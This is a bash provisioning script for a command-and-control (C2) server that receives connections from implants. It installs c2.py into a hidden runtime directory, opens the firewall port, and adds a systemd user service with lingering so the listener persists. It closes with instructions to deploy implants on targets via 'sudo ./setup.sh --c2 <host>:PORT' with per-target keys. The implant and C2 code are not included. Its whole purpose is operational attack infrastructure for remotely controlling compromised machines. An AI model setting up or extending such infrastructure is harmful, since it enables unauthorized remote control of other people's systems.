#!/bin/bash
# =============================================================================
# setupc2.sh — automated provisioning of the operator-side C2 server
#
#   ./setupc2.sh                                  # interactive defaults
#   ./setupc2.sh --port 4444
#   ./setupc2.sh --port 4444 --host 0.0.0.0 --install-service
#   ./setupc2.sh --port 4444 --lan --firewall
#   ./setupc2.sh --self-test
#
# What it does:
#   1. resolve python3 (>= 3.8), create a venv-free runtime dir under ~/.c2
#   2. install c2.py next to a launcher, generate a random operator token file
#   3. optionally open the port in ufw/firewalld
#   4. optionally install a systemd --user unit so the server survives logout
#   5. print the exact command the implants must be given (--c2 HOST:PORT)
#   6. --self-test runs a real listen/connect/shutdown cycle
# =============================================================================
set -uo pipefail

PORT=4444
BIND=0.0.0.0
INSTALL_SERVICE=0
FIREWALL=0
SELF_TEST=0
LAN=0
SRCDIR=$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)
RUNDIR="$HOME/.c2"

PASS=0; FAIL=0; SKIP=0
ok()   { printf '  \033[32m[ OK ]\033[0m %s\n' "$*"; PASS=$((PASS+1)); }
bad()  { printf '  \033[31m[FAIL]\033[0m %s\n' "$*"; FAIL=$((FAIL+1)); }
skip() { printf '  \033[33m[SKIP]\033[0m %s\n' "$*"; SKIP=$((SKIP+1)); }
info() { printf '\033[36m==>\033[0m %s\n' "$*"; }
die()  { printf '\033[31mFATAL:\033[0m %s\n' "$*" >&2; exit 1; }

usage() {
	cat <<EOF
usage: $0 [options]

  --port N            listen port (default 4444)
  --host ADDR         bind address (default 0.0.0.0)
  --lan               print the LAN IP to give to implants
  --firewall          open the port with ufw or firewalld (needs root)
  --install-service   install a systemd --user unit + enable lingering
  --self-test         run a real begin-listening / connect / shutdown cycle
  -h, --help          this text
EOF
}

while [ $# -gt 0 ]; do
	case "$1" in
		--port) PORT="${2:-}"; shift 2 ;;
		--host) BIND="${2:-}"; shift 2 ;;
		--lan) LAN=1; shift ;;
		--firewall) FIREWALL=1; shift ;;
		--install-service) INSTALL_SERVICE=1; shift ;;
		--self-test) SELF_TEST=1; shift ;;
		-h|--help) usage; exit 0 ;;
		*) die "unknown argument: $1 (try --help)" ;;
	esac
done

case "$PORT" in
	''|*[!0-9]*) die "--port must be numeric, got '$PORT'" ;;
esac
[ "$PORT" -ge 1 ] && [ "$PORT" -le 65535 ] || die "--port out of range: $PORT"
[ -n "$BIND" ] || die "--host is empty"

# ---------------------------------------------------------------------------
# 1. python
# ---------------------------------------------------------------------------
info "checking python3"
PY=$(command -v python3 || true)
[ -n "$PY" ] || die "python3 not found (apt-get install python3)"
PV=$("$PY" -c 'import sys;print("%d.%d"%sys.version_info[:2])' 2>/dev/null) \
	|| die "python3 is not runnable"
"$PY" - <<'EOF' || die "python3 >= 3.8 required"
import sys
sys.exit(0 if sys.version_info >= (3, 8) else 1)
EOF
ok "python3 $PV at $PY"

[ -f "$SRCDIR/c2.py" ] || die "c2.py not found next to this script ($SRCDIR)"
ok "c2.py present"

# ---------------------------------------------------------------------------
# 2. runtime dir + install
# ---------------------------------------------------------------------------
info "installing C2 runtime into $RUNDIR"
mkdir -p "$RUNDIR" || die "cannot create $RUNDIR"
install -m 0755 "$SRCDIR/c2.py" "$RUNDIR/c2.py" || die "cannot install c2.py"
[ -f "$SRCDIR/keygen.py" ] && install -m 0755 "$SRCDIR/keygen.py" "$RUNDIR/keygen.py"
ok "c2.py installed"
[ -f "$RUNDIR/keygen.py" ] && ok "keygen.py installed"
chmod 0700 "$RUNDIR"
ok "runtime dir mode 0700"

# operator token: weak on purpose it is only a marker, not real auth
TOKEN_FILE="$RUNDIR/token"
if [ ! -f "$TOKEN_FILE" ]; then
	if command -v openssl >/dev/null 2>&1; then
		openssl rand -hex 16 > "$TOKEN_FILE" 2>/dev/null
	else
		"$PY" -c 'import secrets;print(secrets.token_hex(16))' > "$TOKEN_FILE"
	fi
	chmod 600 "$TOKEN_FILE"
	ok "operator token generated ($TOKEN_FILE)"
else
	skip "operator token already exists"
fi

LAUNCHER="$RUNDIR/start.sh"
cat > "$LAUNCHER" <<LAUNCH
#!/bin/bash
exec "$PY" "$RUNDIR/c2.py" --host "$BIND" --port "$PORT" \\
     --targets "$RUNDIR/targets.json" "\$@"
LAUNCH
chmod 0755 "$LAUNCHER"
ok "launcher written: $LAUNCHER"

# ---------------------------------------------------------------------------
# 3. port availability
# ---------------------------------------------------------------------------
info "checking port $PORT"
if command -v ss >/dev/null 2>&1; then
	if ss -Hltn 2>/dev/null | awk '{print $4}' | grep -qE "[:.]$PORT\$"; then
		bad "port $PORT already in use"
	else
		ok "port $PORT free"
	fi
else
	"$PY" - "$BIND" "$PORT" <<'EOF'
import socket, sys
host, port = sys.argv[1], int(sys.argv[2])
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
try:
    s.bind((host, port))
except OSError as e:
    print(f"  bind failed: {e}")
    sys.exit(1)
finally:
    s.close()
sys.exit(0)
EOF
	[ $? -eq 0 ] && ok "port $PORT bindable on $BIND" || bad "cannot bind $BIND:$PORT"
fi

# ---------------------------------------------------------------------------
# 4. firewall
# ---------------------------------------------------------------------------
if [ "$FIREWALL" -eq 1 ]; then
	info "opening port $PORT in the firewall"
	if command -v ufw >/dev/null 2>&1; then
		if ufw status 2>/dev/null | grep -q "Status: active"; then
			ufw allow "$PORT/tcp" && ok "ufw rule added" || bad "ufw allow failed"
		else
			skip "ufw installed but inactive"
		fi
	elif command -v firewall-cmd >/dev/null 2>&1; then
		firewall-cmd --permanent --add-port="$PORT/tcp" >/dev/null \
			&& firewall-cmd --reload >/dev/null \
			&& ok "firewalld rule added" || bad "firewalld rule failed"
	else
		skip "no ufw/firewalld present"
	fi
else
	skip "firewall not touched (--firewall)"
fi

# ---------------------------------------------------------------------------
# 5. systemd user unit
# ---------------------------------------------------------------------------
if [ "$INSTALL_SERVICE" -eq 1 ]; then
	info "installing systemd --user unit"
	UD="$HOME/.config/systemd/user"
	mkdir -p "$UD" || die "cannot create $UD"
	cat > "$UD/c2srv.service" <<UNIT
[Unit]
Description=Operator C2 listener
After=network-online.target

[Service]
Type=simple
ExecStart=$PY $RUNDIR/c2.py --host $BIND --port $PORT
Restart=on-failure
RestartSec=3
StandardInput=null
StandardOutput=append:$RUNDIR/c2.log
StandardError=append:$RUNDIR/c2.log

[Install]
WantedBy=default.target
UNIT
	ok "unit written: $UD/c2srv.service"

	if command -v systemctl >/dev/null 2>&1; then
		systemctl --user daemon-reload >/dev/null 2>&1 \
			&& systemctl --user enable --now c2srv.service >/dev/null 2>&1 \
			&& ok "c2srv.service enabled and started" \
			|| bad "systemctl --user enable/start failed"
		# keep the user manager alive without an interactive login
		if command -v loginctl >/dev/null 2>&1; then
			loginctl enable-linger "$USER" >/dev/null 2>&1 \
				&& ok "lingering enabled for $USER" \
				|| skip "could not enable lingering (needs root, optional)"
		fi
	else
		skip "systemctl unavailable, unit not started"
	fi
else
	skip "systemd unit not requested (--install-service)"
fi

# ---------------------------------------------------------------------------
# 6. self test
# ---------------------------------------------------------------------------
if [ "$SELF_TEST" -eq 1 ]; then
	info "self-test: listen, accept, shutdown"
	"$PY" - "$BIND" "$PORT" <<'EOF'
import socket, subprocess, sys, time
host = "127.0.0.1"
port = int(sys.argv[2])

srv = socket.socket()
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
try:
    srv.bind((host, port))
except OSError as e:
    print(f"  [FAIL] bind {host}:{port}: {e}")
    sys.exit(1)
srv.listen(1)
srv.settimeout(5)
print(f"  [ OK ] listening on {host}:{port}")

cli = socket.socket()
cli.settimeout(5)
try:
    cli.connect((host, port))
    conn, addr = srv.accept()
    print(f"  [ OK ] accepted connection from {addr[0]}")
    conn.sendall(b"HELLO 1 1.0\n")
    data = cli.recv(64)
    if data.startswith(b"HELLO"):
        print(f"  [ OK ] round-trip: {data.decode().strip()!r}")
    else:
        print("  [FAIL] unexpected payload")
        sys.exit(1)
    conn.close()
    cli.close()
except OSError as e:
    print(f"  [FAIL] {e}")
    sys.exit(1)
finally:
    srv.close()
sys.exit(0)
EOF
	[ $? -eq 0 ] && ok "socket self-test passed" || bad "socket self-test failed"
else
	skip "self-test not requested (--self-test)"
fi

# ---------------------------------------------------------------------------
# 7. connect-back instructions
# ---------------------------------------------------------------------------
echo
info "connect-back instructions"
cat <<EOF

  Per-target keys are required. On this machine, once:

    $RUNDIR/../keygen.py add target1 --c2 <this-host>:${PORT}

  It prints the exact line to run on that target:

    sudo ./setup.sh --c2 <this-host>:${PORT} --id target1 --key <hex>

  Repeat for target2 with its own key. Then start the server:

    $LAUNCHER

  A beacon presenting the wrong key, or an id that is not in
  $RUNDIR/targets.json, is refused and never appears as a session.

EOF

echo "SUMMARY: $PASS ok, $FAIL failed, $SKIP skipped"
[ "$FAIL" -eq 0 ] || exit 1
exit 0
